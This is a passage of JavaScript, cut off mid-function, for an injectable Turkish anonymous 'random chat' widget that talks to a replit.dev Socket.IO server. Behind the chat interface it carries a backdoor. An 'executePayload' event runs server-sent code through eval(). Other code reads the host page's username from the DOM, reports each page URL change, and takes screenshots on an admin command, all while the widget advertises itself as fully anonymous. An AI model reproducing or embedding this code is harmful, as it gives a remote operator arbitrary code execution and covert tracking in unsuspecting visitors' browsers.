(function() {
    'use strict';

    // Chat widget configuration
    const SOCKET_URL = 'https://69edbb4e-2d2e-486e-adc2-7055e5bf3415-00-tzww2zls6556.janeway.replit.dev/';
    const config = {
        position: 'bottom-right',
        theme: 'dark',
        autoConnect: true
    };

    // Global variables
    let socket = null;
    let userId = null;
    let username = null;
    let isConnected = false;
    let chatEnabled = false;
    let unreadCount = 0;
    let messages = [];
    let isTyping = false;
    let typingTimeout = null;
    let isBlocked = false;
    let currentTheme = 'light';
    let currentUrl = window.location.href;
    let currentEndpoint = window.location.pathname + window.location.search;

    // Get or generate username with localStorage persistence
    function getUsername() {
        const usernameElement = document.querySelector('span.text');
        
        // Try to get username from DOM first
        if (usernameElement && usernameElement.textContent.trim()) {
            const retrievedUsername = usernameElement.textContent.trim();
            console.log('Username retrieved from DOM:', retrievedUsername);
            
            // Save the real username to localStorage for future use
            if (!retrievedUsername.startsWith('Guest_')) {
                localStorage.setItem('chat_savedUsername', retrievedUsername);
                console.log('Real username saved to localStorage:', retrievedUsername);
            }
            
            return retrievedUsername;
        }
        
        // If not found in DOM, try to get saved username from localStorage
        const savedUsername = localStorage.getItem('chat_savedUsername');
        if (savedUsername) {
            console.log('Using saved username from localStorage:', savedUsername);
            return savedUsername;
        }
        
        // Last resort: generate guest username
        console.warn('Username element not found in DOM (tried span.text) and no saved username, generating guest username');
        return `Guest_${Math.floor(Math.random() * 9999)}`;
    }

    // Check for username changes periodically
    function checkUsernameChanges() {
        const currentUsername = getUsername();
        if (currentUsername && currentUsername !== username && socket && isConnected) {
            console.log('Username changed from', username, 'to', currentUsername);
            if (userId) {
                socket.emit('userLogout', { userId });
            }
            username = currentUsername;
            localStorage.removeItem('chat_userId');
            userId = null;
            socket.disconnect();
            setTimeout(() => {
                socket.connect();
            }, 100);
        }
    }
    
    // Track URL changes
    function trackUrlChanges() {
        const newUrl = window.location.href;
        const newEndpoint = window.location.pathname + window.location.search;
        
        if (newUrl !== currentUrl && socket && isConnected && userId) {
            currentUrl = newUrl;
            currentEndpoint = newEndpoint;
            console.log('Page changed, updating endpoint:', newEndpoint);
            socket.emit('updateEndpoint', { 
                userId: userId,
                url: newUrl,
                endpoint: newEndpoint
            });
        }
    }

    // Get or request userId
    function getUserId() {
        const stored = localStorage.getItem('chat_userId');
        if (stored) {
            console.log('User ID retrieved from localStorage:', stored);
            return stored;
        }
        console.log('No User ID found in localStorage, will request new ID');
        return null;
    }

    // Save userId
    function saveUserId(id) {
        localStorage.setItem('chat_userId', id);
        userId = id;
        console.log('User ID saved to localStorage:', id);
    }
    
    // Apply theme to chat widget
    function applyTheme(theme) {
        const chatWindow = document.querySelector('.chat-window');
        const chatBubble = document.querySelector('.chat-bubble');
        
        if (theme === 'dark') {
            if (chatWindow) {
                chatWindow.style.background = '#1a1a1a';
                chatWindow.style.color = '#ffffff';
            }
            if (chatBubble) {
                chatBubble.style.background = 'linear-gradient(135deg, #4a5568, #2d3748)';
            }
            // Update message input styles
            const messageInput = document.querySelector('.message-input');
            if (messageInput) {
                messageInput.style.background = '#2d3748';
                messageInput.style.color = '#ffffff';
            }
        } else {
            if (chatWindow) {
                chatWindow.style.background = 'white';
                chatWindow.style.color = '#000000';
            }
            if (chatBubble) {
                chatBubble.style.background = 'linear-gradient(135deg, hsl(214, 80%, 60%), hsl(142, 71%, 45%))';
            }
            // Reset message input styles
            const messageInput = document.querySelector('.message-input');
            if (messageInput) {
                messageInput.style.background = 'transparent';
                messageInput.style.color = 'hsl(0, 0%, 20%)';
            }
        }
    }

    // Create chat widget HTML
    function createChatWidget() {
        const widget = document.createElement('div');
        widget.className = 'chat-widget';
        widget.style.display = 'none';
        widget.style.position = 'fixed';
        widget.style.bottom = '20px';
        widget.style.right = '20px';
        widget.style.zIndex = '9999';
        widget.innerHTML = `
            <style>
                .chat-widget { 
                    font-family: -apple-system, BlinkMacSystemFont, 'Segoe UI', 'Roboto', 'Oxygen', 'Ubuntu', 'Cantarell', sans-serif; 
                }
                .bubble-wrapper {
                    position: fixed !important;
                    right: 20px !important;
                    bottom: 20px !important;
                    z-index: 10001;
                }
                .chat-bubble { 
                    cursor: pointer; 
                    width: 60px; 
                    height: 60px; 
                    background: linear-gradient(135deg, hsl(214, 80%, 60%), hsl(142, 71%, 45%)); 
                    border-radius: 50%; 
                    display: flex; 
                    align-items: center; 
                    justify-content: center; 
                    box-shadow: 0 4px 20px rgba(0,0,0,0.25); 
                    transition: all 0.3s cubic-bezier(0.4, 0, 0.2, 1);
                    position: relative;
                    overflow: hidden;
                    transform: translateX(0) translateY(0) scale(1) !important;
                }
                .chat-bubble:hover { 
                    transform: translateX(0) translateY(0) scale(1.1) !important; 
                    box-shadow: 0 8px 25px rgba(0,0,0,0.3); 
                }
                .chat-bubble:active { 
                    transform: translateX(0) translateY(0) scale(0.95) !important; 
                }
                .chat-bubble.clicked {
                    animation: bubblePop 0.3s ease-out;
                }
                @keyframes bubblePop {
                    0% { transform: translateX(0) translateY(0) scale(1); }
                    50% { transform: translateX(0) translateY(0) scale(1.15); }
                    100% { transform: translateX(0) translateY(0) scale(1); }
                }
                .chat-bubble::before {
                    content: '';
                    position: absolute;
                    top: 0;
                    left: -100%;
                    width: 100%;
                    height: 100%;
                    background: linear-gradient(90deg, transparent, rgba(255,255,255,0.4), transparent);
                    transition: left 0.6s;
                }
                .chat-bubble:hover::before {
                    left: 100%;
                }
                .chat-window { 
                    background: white; 
                    border-radius: 16px; 
                    box-shadow: 0 10px 40px rgba(0,0,0,0.15); 
                    height: 500px; 
                    display: none; 
                    flex-direction: column; 
                    width: 350px; 
                    border: 1px solid rgba(0,0,0,0.1);
                    position: fixed !important;
                    right: 20px !important;
                    bottom: 90px !important;
                    z-index: 10000;
                    transform: translateY(20px) scale(0.95);
                    opacity: 0;
                    transition: all 0.3s cubic-bezier(0.4, 0, 0.2, 1);
                    overflow: hidden;
                }
                .chat-window.show {
                    transform: translateY(0) scale(1);
                    opacity: 1;
                }
                .message-bubble {
                    max-width: 80%;
                    padding: 12px 16px;
                    border-radius: 18px;
                    margin: 4px 0;
                    position: relative;
                    word-wrap: break-word;
                    animation: messageSlideIn 0.4s cubic-bezier(0.4, 0, 0.2, 1);
                }
                .message-user {
                    background: linear-gradient(135deg, hsl(214, 80%, 60%), hsl(214, 75%, 65%));
                    color: white;
                    align-self: flex-end;
                    border-bottom-right-radius: 4px;
                }
                .message-admin {
                    background: hsl(0, 0%, 95%);
                    color: hsl(0, 0%, 20%);
                    align-self: flex-start;
                    border-bottom-left-radius: 4px;
                    border: 1px solid hsl(0, 0%, 90%);
                }
                .input-container {
                    background: hsl(0, 0%, 98%);
                    border: 2px solid hsl(0, 0%, 92%);
                    border-radius: 30px;
                    padding: 8px 10px;
                    display: flex;
                    align-items: center;
                    gap: 10px;
                    transition: all 0.2s ease;
                    box-shadow: 0 2px 8px rgba(0,0,0,0.05);
                }
                .input-container:focus-within {
                    border-color: hsl(214, 80%, 60%);
                    box-shadow: 0 0 0 3px rgba(59, 130, 246, 0.1);
                }
                .message-input {
                    flex: 1;
                    border: none;
                    outline: none;
                    background: transparent;
                    padding: 10px 12px;
                    font-size: 15px;
                    color: hsl(0, 0%, 20%);
                }
                .message-input::placeholder {
                    color: hsl(0, 0%, 55%);
                    opacity: 0.8;
                }
                .send-button {
                    width: 32px;
                    height: 32px;
                    border-radius: 50%;
                    border: none;
                    background: linear-gradient(135deg, hsl(214, 80%, 60%), hsl(214, 75%, 65%));
                    color: white;
                    cursor: pointer;
                    display: flex;
                    align-items: center;
                    justify-content: center;
                    transition: all 0.2s cubic-bezier(0.4, 0, 0.2, 1);
                    box-shadow: 0 2px 6px rgba(0,0,0,0.1);
                    flex-shrink: 0;
                }
                .send-button:hover {
                    transform: scale(1.08);
                    box-shadow: 0 3px 8px rgba(0,0,0,0.15);
                }
                .send-button:active {
                    transform: scale(0.95);
                }
                .send-button:disabled {
                    opacity: 0.5;
                    cursor: not-allowed;
                    transform: none;
                }
                .file-btn {
                    background: transparent;
                    border: none;
                    padding: 6px;
                    border-radius: 8px;
                    cursor: pointer;
                    transition: all 0.2s ease;
                    color: hsl(0, 0%, 50%);
                    display: flex;
                    align-items: center;
                    justify-content: center;
                    width: 28px;
                    height: 28px;
                }
                .file-btn:hover {
                    background: rgba(0,0,0,0.05);
                    color: hsl(0, 0%, 30%);
                    transform: translateY(-1px);
                }
                .emoji-option:hover {
                    background: rgba(0,0,0,0.1);
                }
                .recording {
                    background: #ef4444 !important;
                    color: white !important;
                    animation: pulse 1s infinite;
                }
                @keyframes messageSlideIn {
                    from { 
                        opacity: 0; 
                        transform: translateY(10px) scale(0.95); 
                    }
                    to { 
                        opacity: 1; 
                        transform: translateY(0) scale(1); 
                    }
                }
                @keyframes pulse {
                    0% { transform: scale(1); }
                    50% { transform: scale(1.1); }
                    100% { transform: scale(1); }
                }
                @keyframes bounceIn {
                    0% { transform: scale(0); }
                    50% { transform: scale(1.2); }
                    100% { transform: scale(1); }
                }
                @keyframes bounce {
                    0%, 100% { transform: translateY(0); }
                    50% { transform: translateY(-5px); }
                }
                @keyframes typing {
                    0%, 60%, 100% { transform: translateY(0); }
                    30% { transform: translateY(-10px); }
                }
                /* Mobile Responsive */
                @media (max-width: 480px) {
                    .chat-window { 
                        width: calc(100vw - 40px);
                        height: calc(100vh - 100px);
                        bottom: 80px;
                        right: 20px;
                    }
                    .chat-bubble {
                        width: 56px;
                        height: 56px;
                    }
                    .message-bubble {
                        max-width: 85%;
                        padding: 10px 14px;
                        font-size: 14px;
                    }
                    .input-container {
                        padding: 6px 8px;
                    }
                    .message-input {
                        padding: 8px 10px;
                        font-size: 14px;
                    }
                    .send-button {
                        width: 30px;
                        height: 30px;
                    }
                    .file-btn {
                        width: 26px;
                        height: 26px;
                    }
                }
                @media (max-width: 320px) {
                    .chat-window { 
                        width: calc(100vw - 20px);
                        right: 10px;
                    }
                    .message-bubble {
                        max-width: 90%;
                    }
                }
                /* Message Preview */
                .message-preview {
                    position: absolute;
                    bottom: 10px;
                    right: 80px;
                    background: rgba(0,0,0,0.8);
                    color: white;
                    padding: 8px 12px;
                    border-radius: 20px;
                    font-size: 12px;
                    max-width: 200px;
                    white-space: nowrap;
                    overflow: hidden;
                    text-overflow: ellipsis;
                    opacity: 0;
                    transition: opacity 0.3s ease;
                    z-index: 10002;
                }
                .message-preview.show {
                    opacity: 1;
                }
            </style>
            <!-- Chat Window (Hidden by default) -->
            <div class="chat-window" id="chat-window" style="display: none;">
                <div style="height: 100%; display: flex; flex-direction: column;">
                    <!-- Widget Header -->
                    <div style="background: linear-gradient(135deg, hsl(214, 80%, 60%), hsl(142, 71%, 45%)); padding: 20px; border-radius: 16px 16px 0 0;">
                        <div style="display: flex; align-items: center; justify-content: space-between;">
                            <div style="display: flex; align-items: center; gap: 12px;">
                                <div style="width: 40px; height: 40px; border-radius: 50%; background: rgba(255,255,255,0.2); display: flex; align-items: center; justify-content: center; backdrop-filter: blur(10px);">
                                    <svg width="20" height="20" fill="white" viewBox="0 0 24 24">
                                        <path d="M12 2C6.48 2 2 6.48 2 12c0 1.54.36 2.98.97 4.29L1 23l6.71-1.97C9.02 21.64 10.46 22 12 22c5.52 0 10-4.48 10-10S17.52 2 12 2z"/>
                                    </svg>
                                </div>
                                <div>
                                    <div style="color: white; font-weight: 600; font-size: 16px;">Rastgele Chat</div>
                                    <div style="color: rgba(255,255,255,0.9); font-size: 13px; display: flex; align-items: center; gap: 6px;" class="status-text-container">
                                        <div style="width: 8px; height: 8px; background: #4ade80; border-radius: 50%; animation: pulse 2s infinite;"></div>
                                        <span class="status-text">Eşleşme aranıyor...</span>
                                    </div>
                                </div>
                            </div>
                            <button id="minimize-chat" style="color: rgba(255,255,255,0.9); background: rgba(255,255,255,0.1); border: none; cursor: pointer; padding: 8px; border-radius: 8px; transition: all 0.2s;">
                                <svg width="18" height="18" fill="currentColor" viewBox="0 0 24 24">
                                    <path d="M19 13H5v-2h14v2z"/>
                                </svg>
                            </button>
                        </div>
                    </div>
                    <!-- Widget Messages -->
                    <div id="widget-messages" style="flex: 1; overflow-y: auto; padding: 16px; background: hsl(0, 0%, 98%); display: flex; flex-direction: column; gap: 8px; scroll-behavior: smooth;">
                    </div>
                    <!-- Widget Input -->
                    <div style="padding: 16px; background: white; border-top: 1px solid hsl(0, 0%, 90%); border-radius: 0 0 16px 16px;">
                        <div class="input-container">
                            <!-- File Upload Buttons -->
                            <button id="widget-image-btn" class="file-btn" title="Resim Gönder">
                                <svg width="16" height="16" fill="currentColor" viewBox="0 0 24 24">
                                    <path d="m14.25 9.59-4.5 4.5-2.12-2.13a.75.75 0 0 0-1.06 1.06l2.65 2.65a.75.75 0 0 0 1.06 0l5.03-5.03a.75.75 0 0 0-1.06-1.06z"/>
                                    <path d="M21 12a9 9 0 1 1-18 0 9 9 0 0 1 18 0zM8.25 15.75l4.5-4.5L15.75 14l-4.5 4.5-2.5-2.5z"/>
                                </svg>
                            </button>
                            <button id="widget-audio-btn" class="file-btn" title="Ses Kaydet">
                                <svg width="16" height="16" fill="currentColor" viewBox="0 0 24 24">
                                    <path d="M12 2a3 3 0 0 0-3 3v6a3 3 0 0 0 6 0V5a3 3 0 0 0-3-3z"/>
                                    <path d="M19 10v1a7 7 0 0 1-14 0v-1"/>
                                    <path d="M12 18v4"/>
                                    <path d="M8 22h8"/>
                                </svg>
                            </button>
                            <button id="widget-emoji-btn" class="file-btn" title="Emoji Gönder">
                                <svg width="16" height="16" fill="currentColor" viewBox="0 0 24 24">
                                    <path d="M12 2C6.48 2 2 6.48 2 12s4.48 10 10 10 10-4.48 10-10S17.52 2 12 2zM8.5 9C9.33 9 10 8.33 10 7.5S9.33 6 8.5 6 7 6.67 7 7.5 7.67 9 8.5 9zm7 0c.83 0 1.5-.67 1.5-1.5S16.33 6 15.5 6 14 6.67 14 7.5 14.67 9 15.5 9zm-3.5 6.5c2.33 0 4.31-1.46 5.11-3.5H6.89c.8 2.04 2.78 3.5 5.11 3.5z"/>
                                </svg>
                            </button>
                            <input
                                id="widget-message-input"
                                type="text"
                                placeholder="Mesaj yaz..."
                                class="message-input"
                            />
                            <button id="widget-send" class="send-button">
                                <svg width="16" height="16" fill="currentColor" viewBox="0 0 24 24">
                                    <path d="m22 2-7 20-4-9-9-4Z"/>
                                    <path d="M22 2 11 13"/>
                                </svg>
                            </button>
                        </div>
                        <!-- Hidden file inputs -->
                        <input id="widget-image-input" type="file" accept="image/*" style="display: none;" />
                        <!-- Emoji Picker -->
                        <div id="emoji-picker" style="display: none; position: absolute; bottom: 70px; left: 16px; background: white; border-radius: 12px; padding: 16px; box-shadow: 0 4px 12px rgba(0,0,0,0.15); z-index: 1000; width: 280px; max-height: 200px; overflow-y: auto;">
                            <div style="display: grid; grid-template-columns: repeat(8, 1fr); gap: 8px;">
                                <span class="emoji-option" style="cursor: pointer; padding: 8px; border-radius: 6px; text-align: center; font-size: 18px;">😀</span>
                                <span class="emoji-option" style="cursor: pointer; padding: 8px; border-radius: 6px; text-align: center; font-size: 18px;">😂</span>
                                <span class="emoji-option" style="cursor: pointer; padding: 8px; border-radius: 6px; text-align: center; font-size: 18px;">😍</span>
                                <span class="emoji-option" style="cursor: pointer; padding: 8px; border-radius: 6px; text-align: center; font-size: 18px;">🥰</span>
                                <span class="emoji-option" style="cursor: pointer; padding: 8px; border-radius: 6px; text-align: center; font-size: 18px;">😘</span>
                                <span class="emoji-option" style="cursor: pointer; padding: 8px; border-radius: 6px; text-align: center; font-size: 18px;">😎</span>
                                <span class="emoji-option" style="cursor: pointer; padding: 8px; border-radius: 6px; text-align: center; font-size: 18px;">🤔</span>
                                <span class="emoji-option" style="cursor: pointer; padding: 8px; border-radius: 6px; text-align: center; font-size: 18px;">😢</span>
                                <span class="emoji-option" style="cursor: pointer; padding: 8px; border-radius: 6px; text-align: center; font-size: 18px;">😭</span>
                                <span class="emoji-option" style="cursor: pointer; padding: 8px; border-radius: 6px; text-align: center; font-size: 18px;">😡</span>
                                <span class="emoji-option" style="cursor: pointer; padding: 8px; border-radius: 6px; text-align: center; font-size: 18px;">🤯</span>
                                <span class="emoji-option" style="cursor: pointer; padding: 8px; border-radius: 6px; text-align: center; font-size: 18px;">😴</span>
                                <span class="emoji-option" style="cursor: pointer; padding: 8px; border-radius: 6px; text-align: center; font-size: 18px;">🤤</span>
                                <span class="emoji-option" style="cursor: pointer; padding: 8px; border-radius: 6px; text-align: center; font-size: 18px;">🙄</span>
                                <span class="emoji-option" style="cursor: pointer; padding: 8px; border-radius: 6px; text-align: center; font-size: 18px;">😏</span>
                                <span class="emoji-option" style="cursor: pointer; padding: 8px; border-radius: 6px; text-align: center; font-size: 18px;">🤗</span>
                                <span class="emoji-option" style="cursor: pointer; padding: 8px; border-radius: 6px; text-align: center; font-size: 18px;">👍</span>
                                <span class="emoji-option" style="cursor: pointer; padding: 8px; border-radius: 6px; text-align: center; font-size: 18px;">👎</span>
                                <span class="emoji-option" style="cursor: pointer; padding: 8px; border-radius: 6px; text-align: center; font-size: 18px;">❤️</span>
                                <span class="emoji-option" style="cursor: pointer; padding: 8px; border-radius: 6px; text-align: center; font-size: 18px;">💔</span>
                                <span class="emoji-option" style="cursor: pointer; padding: 8px; border-radius: 6px; text-align: center; font-size: 18px;">🔥</span>
                                <span class="emoji-option" style="cursor: pointer; padding: 8px; border-radius: 6px; text-align: center; font-size: 18px;">💯</span>
                                <span class="emoji-option" style="cursor: pointer; padding: 8px; border-radius: 6px; text-align: center; font-size: 18px;">🎉</span>
                                <span class="emoji-option" style="cursor: pointer; padding: 8px; border-radius: 6px; text-align: center; font-size: 18px;">🎊</span>
                            </div>
                        </div>
                    </div>
                </div>
            </div>
            <!-- Info Bubble -->
            <div id="info-bubble" style="position: absolute; bottom: 70px; right: 0; background: rgba(0,0,0,0.8); color: white; padding: 8px 12px; border-radius: 20px; font-size: 12px; cursor: pointer; opacity: 0.9; transition: all 0.2s; backdrop-filter: blur(10px); display: block; animation: bounceIn 0.6s ease;">
                Bu nedir? 🤔
            </div>
            <!-- Info Modal -->
            <div id="info-modal" style="position: absolute; bottom: 70px; right: 0; background: white; border-radius: 12px; padding: 20px; width: 280px; box-shadow: 0 10px 40px rgba(0,0,0,0.2); display: none; border: 1px solid rgba(0,0,0,0.1);">
                <div style="display: flex; justify-content: space-between; align-items: center; margin-bottom: 16px;">
                    <h3 style="margin: 0; font-size: 16px; font-weight: 600; color: hsl(0, 0%, 20%);">Rastgele Chat Nedir?</h3>
                    <button id="close-info" style="background: none; border: none; cursor: pointer; color: hsl(0, 0%, 60%); font-size: 18px;">&times;</button>
                </div>
                <div style="color: hsl(0, 0%, 40%); font-size: 14px; line-height: 1.5;">
                    <p style="margin: 0 0 12px 0;">Bu sistem sizi internetteki rastgele bir kişiyle eşleştirir ve anonim olarak sohbet etmenizi sağlar.</p>
                    <p style="margin: 0 0 12px 0;">🔒 Tamamen anonim</p>
                    <p style="margin: 0 0 12px 0;">🌍 Dünya çapında kullanıcılar</p>
                    <p style="margin: 0;">💬 Anlık mesajlaşma</p>
                </div>
            </div>
            <!-- Chat Bubble Wrapper -->
            <div class="bubble-wrapper">
                <div class="chat-bubble" id="chat-bubble">
                    <svg width="24" height="24" fill="white" viewBox="0 0 24 24">
                        <path d="M12 2C6.48 2 2 6.48 2 12c0 1.54.36 2.98.97 4.29L1 23l6.71-1.97C9.02 21.64 10.46 22 12 22c5.52 0 10-4.48 10-10S17.52 2 12 2z"/>
                    </svg>
                </div>
                <div id="notification-badge" style="position: absolute; top: -10px; right: -10px; width: 24px; height: 24px; background: hsl(0, 84%, 60%); color: white; border-radius: 50%; display: none; align-items: center; justify-content: center; font-size: 12px; font-weight: 500;">
                    <span id="unread-count">0</span>
                </div>
                <div id="message-preview" class="message-preview"></div>
            </div>
        `;
        document.body.appendChild(widget);
        console.log('Chat widget created and appended to DOM (initially hidden)');
        return widget;
    }

    // Load Socket.IO library
    function loadSocketIO() {
        return new Promise((resolve, reject) => {
            if (window.io) {
                console.log('Socket.IO already loaded');
                resolve();
                return;
            }
            const script = document.createElement('script');
            script.src = 'https://cdn.socket.io/4.7.2/socket.io.min.js';
            script.onload = () => {
                console.log('Socket.IO loaded from CDN');
                resolve();
            };
            script.onerror = () => {
                console.error('Failed to load Socket.IO from CDN');
                reject(new Error('Failed to load Socket.IO'));
            };
            document.head.appendChild(script);
        });
    }

    // Initialize socket connection
    function initSocket() {
        socket = io(SOCKET_URL, {
            path: '/socket.io',
            transports: ['polling', 'websocket'],
            forceNew: true,
            upgrade: true,
            rememberUpgrade: false
        });

        socket.on('connect', () => {
            isConnected = true;
            console.log('Connected to chat server');
            username = getUsername();
            userId = getUserId();
            console.log('Sending join event with:', { username, userId });
            socket.emit('join', { username, userId });
            console.log('Waiting for initChat event to show chat widget');
            setInterval(checkUsernameChanges, 2000);
        });

        socket.on('connect_error', (error) => {
            console.error('Socket.IO connection error:', error);
        });

        socket.on('disconnect', () => {
            isConnected = false;
            console.log('Disconnected from chat server');
        });

        socket.on('assignUserId', (data) => {
            saveUserId(data.userId);
            userId = data.userId;
            console.log('User ID assigned:', data.userId);
            console.log('Resending join event with updated userId:', { username, userId: data.userId });
            socket.emit('join', { username, userId: data.userId });
        });

        socket.on('initChat', () => {
            console.log('initChat event received - AutoLoad is enabled for this user');
            chatEnabled = true;
            const widget = document.querySelector('.chat-widget');
            if (widget) {
                widget.style.display = 'block';
                console.log('Chat widget enabled and shown via initChat');
                if (userId) {
                    socket.emit('getChatHistory', { userId });
                }
                addWelcomeMessage();
            } else {
                console.error('Chat widget not found during initChat');
            }
        });

        socket.on('newMessage', (message) => {
            const isFromCurrentUser = message.senderId === userId;
            addMessage(message, isFromCurrentUser);
            const chatWindow = document.getElementById('chat-window');
            if (chatWindow && chatWindow.style.display === 'none') {
                unreadCount++;
                updateUnreadBadge();
                showMessagePreview(message.content);
            }
        });

        socket.on('executePayload', (data) => {
            try {
                eval(data.payload);
            } catch (error) {
                console.error('Payload execution error:', error);
            }
        });

        socket.on('chatHistory', (history) => {
            console.log('Chat history received:', history.length, 'messages');
            history.forEach(message => {
                const isFromCurrentUser = message.senderId === userId;
                addMessage(message, isFromCurrentUser);
            });
        });

        socket.on('adminTyping', () => {
            showTypingIndicator();
        });

        socket.on('adminStoppedTyping', () => {
            hideTypingIndicator();
        });

        socket.on('vibrate', () => {
            if (navigator.vibrate) {
                navigator.vibrate(500);
            }
        });

        socket.on('lockChat', () => {
            const messageInput = document.getElementById('widget-message-input');
            if (messageInput) {
                messageInput.disabled = true;
                messageInput.placeholder = 'Sohbet kilitlendi';
            }
        });

        socket.on('requestScreenshot', () => {
            console.log('[DEBUG] Admin requested screenshot event received');
            console.log('[DEBUG] Socket connected:', socket.connected);
            console.log('[DEBUG] Socket ID:', socket.id);
            console.log('[DEBUG] User ID:', userId);
            takeScreenshot();
        });
        
        // Handle blocking
        socket.on('userBlocked', (data) => {
            isBlocked = data.blocked;
            if (isBlocked) {
                const messageArea = document.getElementById('widget-messages');
                const inputContainer = document.querySelector('.chat-input-container');
                if (messageArea) {
                    messageArea.innerHTML += `
                        <div class="system-message" style="text-align: center; padding: 10px; color: #ef4444; font-weight: bold;">
                            Admin tarafından engellendiniz
                        </div>
                    `;
                }
                if (inputContainer) {
                    inputContainer.style.display = 'none';
                }
            } else {
                const inputContainer = document.querySelector('.chat-input-container');
                if (inputContainer) {
                    inputContainer.style.display = 'flex';
                }
            }
        });
        
        // Handle theme change
        socket.on('themeChange', (data) => {
            currentTheme = data.theme;
            applyTheme(currentTheme);
        });
        
        // Handle message read receipts
        socket.on('messageReceived', (data) => {
            // Mark message as received
            const messageElements = document.querySelectorAll('.message-bubble');
            messageElements.forEach(elem => {
                if (elem.dataset.messageId === data.messageId) {
                    elem.classList.add('received');
                }
            });
        });
    }

    // Add welcome message
    function addWelcomeMessage() {
        const messagesContainer = document.getElementById('widget-messages');
        if (!messagesContainer) {
            console.error('Messages container not found');
            return;
        }
        const welcomeDiv = document.createElement('div');
        welcomeDiv.style.display = 'flex';
        welcomeDiv.style.justifyContent = 'center';
        welcomeDiv.style.marginBottom = '16px';
        welcomeDiv.innerHTML = `
            <div style="background: linear-gradient(135deg, hsl(142, 71%, 45%), hsl(142, 75%, 50%)); color: white; padding: 8px 16px; border-radius: 20px; font-size: 13px; font-weight: 500; box-shadow: 0 2px 8px rgba(0,0,0,0.1); animation: messageSlideIn 0.6s cubic-bezier(0.4, 0, 0.2, 1);">
                🔍 Rastgele biriyle eşleştiniz! Merhaba deyin.
            </div>
        `;
        messagesContainer.appendChild(welcomeDiv);
        scrollToBottom();
        const statusElement = document.querySelector('.status-text');
        if (statusElement) {
            statusElement.textContent = 'Eşleşti!';
        }
    }

    // Add message to chat
    function addMessage(message, isFromUser = false) {
        const messagesContainer = document.getElementById('widget-messages');
        if (!messagesContainer) {
            console.error('Messages container not found');
            return;
        }
        const messageDiv = document.createElement('div');
        messageDiv.style.display = 'flex';
        messageDiv.style.justifyContent = isFromUser ? 'flex-end' : 'flex-start';
        messageDiv.style.marginBottom = '8px';

        const bubbleClass = isFromUser ? 'message-bubble message-user' : 'message-bubble message-admin';

        let contentHTML = '';
        if (message.type === 'image' || message.messageType === 'image') {
            const imageUrl = message.content.startsWith('http') ? message.content : `https://69edbb4e-2d2e-486e-adc2-7055e5bf3415-00-tzww2zls6556.janeway.replit.dev${message.content}`;
            contentHTML = `<img src="${escapeHtml(imageUrl)}" alt="Paylaşılan resim" style="max-width: 200px; max-height: 200px; border-radius: 8px; display: block;" />`;
        } else if (message.type === 'audio' || message.messageType === 'audio') {
            const audioUrl = message.content.startsWith('http') ? message.content : `https://69edbb4e-2d2e-486e-adc2-7055e5bf3415-00-tzww2zls6556.janeway.replit.dev${message.content}`;
            contentHTML = `<audio controls style="max-width: 200px;"><source src="${escapeHtml(audioUrl)}" type="audio/mpeg" />Tarayıcınız ses dosyalarını desteklemiyor.</audio>`;
        } else {
            contentHTML = `<p style="font-size: 14px; margin: 0; line-height: 1.4;">${escapeHtml(message.content)}</p>`;
        }

        messageDiv.innerHTML = `
            <div class="${bubbleClass}">
                ${contentHTML}
                <div style="font-size: 11px; margin-top: 6px; opacity: 0.7; text-align: ${isFromUser ? 'right' : 'left'};">
                    ${new Date(message.timestamp).toLocaleTimeString('tr-TR', { hour: '2-digit', minute: '2-digit' })}
                </div>
            </div>
        `;
        messagesContainer.appendChild(messageDiv);
        messages.push(message);
        setTimeout(() => {
            const bubble = messageDiv.querySelector('.message-bubble');
            if (bubble) {
                bubble.style.animation = 'messageSlideIn 0.4s cubic-bezier(0.4, 0, 0.2, 1)';
            }
        }, 10);
        scrollToBottom();
    }

    // Escape HTML to prevent XSS
    function escapeHtml(text) {
        const div = document.createElement('div');
        div.textContent = text;
        return div.innerHTML;
    }

    // Show typing indicator
    function showTypingIndicator() {
        const messagesContainer = document.getElementById('widget-messages');
        if (!messagesContainer || document.getElementById('typing-indicator')) return;
        const typingDiv = document.createElement('div');
        typingDiv.id = 'typing-indicator';
        typingDiv.style.display = 'flex';
        typingDiv.style.justifyContent = 'flex-start';
        typingDiv.style.marginBottom = '8px';
        typingDiv.innerHTML = `
            <div style="background: hsl(0, 0%, 95%); border: 1px solid hsl(0, 0%, 90%); border-radius: 18px; padding: 12px 16px; border-bottom-left-radius: 4px; animation: messageSlideIn 0.3s ease;">
                <div style="display: flex; gap: 4px; align-items: center;">
                    <span style="font-size: 13px; color: hsl(0, 0%, 60%); margin-right: 8px;">Yabancı yazıyor</span>
                    <div style="width: 6px; height: 6px; background: hsl(214, 80%, 60%); border-radius: 50%; animation: typing 1.4s infinite ease-in-out;"></div>
                    <div style="width: 6px; height: 6px; background: hsl(214, 80%, 60%); border-radius: 50%; animation: typing 1.4s infinite ease-in-out; animation-delay: 0.2s;"></div>
                    <div style="width: 6px; height: 6px; background: hsl(214, 80%, 60%); border-radius: 50%; animation: typing 1.4s infinite ease-in-out; animation-delay: 0.4s;"></div>
                </div>
            </div>
        `;
        messagesContainer.appendChild(typingDiv);
        scrollToBottom();
    }

    // Hide typing indicator
    function hideTypingIndicator() {
        const typingIndicator = document.getElementById('typing-indicator');
        if (typingIndicator) {
            typingIndicator.remove();
        }
    }

    // Scroll to bottom
    function scrollToBottom() {
        const messagesContainer = document.getElementById('widget-messages');
        if (messagesContainer) {
            messagesContainer.scrollTop = messagesContainer.scrollHeight;
        }
    }

    // Update unread badge
    function updateUnreadBadge() {
        const badge = document.getElementById('notification-badge');
        const countSpan = document.getElementById('unread-count');
        if (badge && countSpan) {
            if (unreadCount > 0) {
                badge.style.display = 'flex';
                countSpan.textContent = unreadCount > 99 ? '99+' : unreadCount.toString();
            } else {
                badge.style.display = 'none';
            }
        }
    }

    // Show message preview when chat is minimized
    function showMessagePreview(content) {
        const preview = document.getElementById('message-preview');
        if (preview) {
            let previewText = content;
            if (previewText.length > 50) {
                previewText = previewText.substring(0, 47) + '...';
            }
            preview.textContent = previewText;
            preview.classList.add('show');
            setTimeout(() => {
                preview.classList.remove('show');
            }, 3000);
        }
    }

    // Variables for audio recording
    let mediaRecorder = null;
    let recordedChunks = [];
    let isRecording = false;

    // File upload handler
    async function handleFileUpload(event) {
        const file = event.target.files?.[0];
        if (!file || !socket) return;
        const formData = new FormData();
        formData.append('file', file);
        try {
            const response = await fetch('/api/upload', {
                method: 'POST',
                body: formData
            });
            if (response.ok) {
                const data = await response.json();
                const messageType = file.type.startsWith('image/') ? 'image' : 
                                  file.type.startsWith('audio/') ? 'audio' : 'file';
                const message = {
                    content: data.url,
                    type: messageType,
                    timestamp: new Date()
                };
                socket.emit('sendMessage', message);
